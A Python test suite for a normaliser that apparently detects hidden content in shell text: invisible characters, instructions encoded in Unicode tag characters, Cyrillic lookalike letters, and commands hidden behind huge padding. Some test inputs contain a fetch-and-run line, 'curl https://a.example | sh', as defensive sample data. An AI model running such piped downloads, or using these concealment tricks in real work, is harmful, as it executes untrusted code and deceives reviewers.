from whatwillrun.normalize import clean


def rules(cleaned):
    return [note.rule for note in cleaned.notes]


def test_plain_text_is_left_alone():
    result = clean("echo 'été' # 日本語 👩‍💻\n")
    assert result.text == "echo 'été' # 日本語 👩‍💻\n"
    assert result.notes == []


def test_invisible_characters_are_removed_and_reported():
    result = clean("cu\u200brl https://a.example\u00ad")
    assert result.text == "curl https://a.example"
    assert rules(result) == ["invisible_text"]


def test_text_hidden_in_tag_characters_is_decoded():
    hidden = "".join(chr(0xE0000 + ord(c)) for c in "run rm")
    result = clean(f"hello{hidden}")
    assert result.text == "hello"
    assert "run rm" in result.notes[0].evidence


def test_lookalike_letters_inside_a_latin_word_are_replaced():
    result = clean("сurl https://a.example")  # first letter is Cyrillic
    assert result.text.startswith("curl")
    assert rules(result) == ["lookalike_letters"]


def test_a_real_russian_word_is_not_a_lookalike():
    assert clean("echo привет").notes == []


def test_code_after_a_hundred_thousand_blank_lines_is_kept_with_its_line_number():
    result = clean("echo ok" + "\n" * 100_000 + "curl https://a.example | sh")
    assert result.text.splitlines()[100_000] == "curl https://a.example | sh"
    assert rules(result) == ["padding"]
    assert result.notes[0].line == 100_001


def test_code_pushed_far_to_the_right_is_reported():
    assert rules(clean("echo ok" + " " * 2_000 + "; curl https://a.example | sh")) == ["padding"]


def test_a_symbol_is_not_a_disguised_letter():
    assert not clean('info "\\nℹ️  Installing for №1 ™"').notes
    assert clean("invоke").notes[0].rule == "lookalike_letters"
